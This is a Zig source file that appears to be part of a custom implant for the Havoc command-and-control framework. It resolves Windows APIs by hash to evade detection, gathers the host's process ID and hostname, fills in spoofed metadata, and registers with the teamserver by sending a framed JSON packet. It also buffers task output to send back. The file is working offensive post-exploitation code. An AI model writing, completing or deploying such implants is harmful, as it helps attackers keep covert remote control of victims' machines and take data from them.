const std = @import("std");
const root = @import("../root.zig");
const common = root.common;
const defs = root.definitions;
const resolver = root.api.resolver;
const client = @import("client.zig");
const dbg = common.dbg;

pub var registered_agent_id_str: [4]u8 = undefined;
pub var task_output_buffer: [32768]u8 = undefined;
pub var task_output_len: usize = 0;

pub fn get_random_string(out: *[4]u8) void {
    const system_time_ptr = @as(*const [2]u32, @ptrFromInt(0x7FFE0008));
    const seed = @as(u64, system_time_ptr[0]) ^ (@as(u64, system_time_ptr[1]) << 32);
    var prng = std.Random.DefaultPrng.init(seed);
    const random = prng.random();

    const charset = "abcdefghijklmnopqrstuvwxyz";
    for (out, 0..) |_, i| {
        out[i] = charset[random.uintLessThan(usize, charset.len)];
    }
}

pub fn registerAgent(allocator: std.mem.Allocator) !bool {
    dbg("Registering Agent with Havoc Teamserver...", .{});

    // 1. Resolve APIs
    const getpid: defs.KERNEL32.GET_CURRENT_PROCESS_ID = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GETCURRENTPROCESSID) orelse return false);
    const gethostname: defs.KERNEL32.GET_COMPUTER_NAME_W = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GETCOMPUTERNAMEW) orelse return false);
    
    // 2. Get Metadata
    var pid_str_buf: [16]u8 = undefined;
    const pid_str = try std.fmt.bufPrint(&pid_str_buf, "{d}", .{getpid()});

    var hostname_w: [64:0]u16 = undefined;
    var hostname_size: u32 = hostname_w.len;
    var hostname_utf8: [64]u8 = undefined;
    var hostname_len: usize = 0;

    if (gethostname(&hostname_w, &hostname_size) != 0) {
        var i: usize = 0;
        while (i < hostname_size and i < hostname_utf8.len) : (i += 1) {
            const c = hostname_w[i];
            if (c == 0) break;
            hostname_utf8[i] = if (c < 128) @as(u8, @truncate(c)) else '?';
        }
        hostname_len = i;
    }
    const hostname = if (hostname_len > 0) hostname_utf8[0..hostname_len] else "ZIG-STATION";

    const RegisterData = struct {
        AgentID: []const u8,
        Hostname: []const u8,
        Username: []const u8,
        Domain: []const u8 = "",
        InternalIP: []const u8,
        @"Process Path": []const u8 = "C:\\Windows\\System32\\cmd.exe",
        @"Process ID": []const u8,
        @"Process Parent ID": []const u8 = "0",
        @"Process Arch": []const u8 = "x64",
        @"Process Elevated": u32 = 0,
        @"OS Build": []const u8 = "NOT IMPLEMENTED YET",
        Sleep: u32 = 1,
        @"Process Name": []const u8 = "cmd.exe",
        @"OS Version": []const u8 = "10.0.1.0.19045",
    };

    const reg_data = RegisterData{
        .AgentID = &registered_agent_id_str,
        .Hostname = hostname,
        .Username = "ADMIN",
        .InternalIP = "192.168.1.50",
        .@"Process ID" = pid_str,
    };

    var data_buf: [2048]u8 = undefined;
    var data_w = std.Io.Writer.fixed(&data_buf);
    try std.json.Stringify.value(reg_data, .{}, &data_w);
    const data_json = data_w.buffered();

    const HavocRequest = struct {
        task: []const u8,
        data: []const u8,
    };

    var req_buf: [4096]u8 = undefined;
    var req_w = std.Io.Writer.fixed(&req_buf);
    try std.json.Stringify.value(HavocRequest{ .task = "register", .data = data_json }, .{}, &req_w);
    const req_json = req_w.buffered();

    var final_packet = std.ArrayList(u8).empty;
    defer final_packet.deinit(allocator);

    const total_size: u32 = @as(u32, @intCast(req_json.len + 12));
    var size_bytes: [4]u8 = undefined;
    std.mem.writeInt(u32, &size_bytes, total_size, .big);

    try final_packet.appendSlice(allocator, &size_bytes);
    try final_packet.appendSlice(allocator, "AAAA");
    try final_packet.appendSlice(allocator, &registered_agent_id_str);
    try final_packet.appendSlice(allocator, req_json);

    const response = try client.sendHavocRequest(allocator, final_packet.items);
    if (response) |res| {
        dbg("Havoc Registration attempt. Server returned: {s}", .{res});
        const success = std.mem.indexOf(u8, res, "registered") != null;
        allocator.free(res);
        return success;
    }

    return false;
}

pub fn reportTaskOutput(allocator: std.mem.Allocator, task_id: u32, output: []const u8) !void {
    _ = allocator;
    _ = task_id;
    const copy_len = @min(output.len, task_output_buffer.len - task_output_len);
    std.mem.copyForwards(u8, task_output_buffer[task_output_len..], output[0..copy_len]);
    task_output_len += copy_len;
}
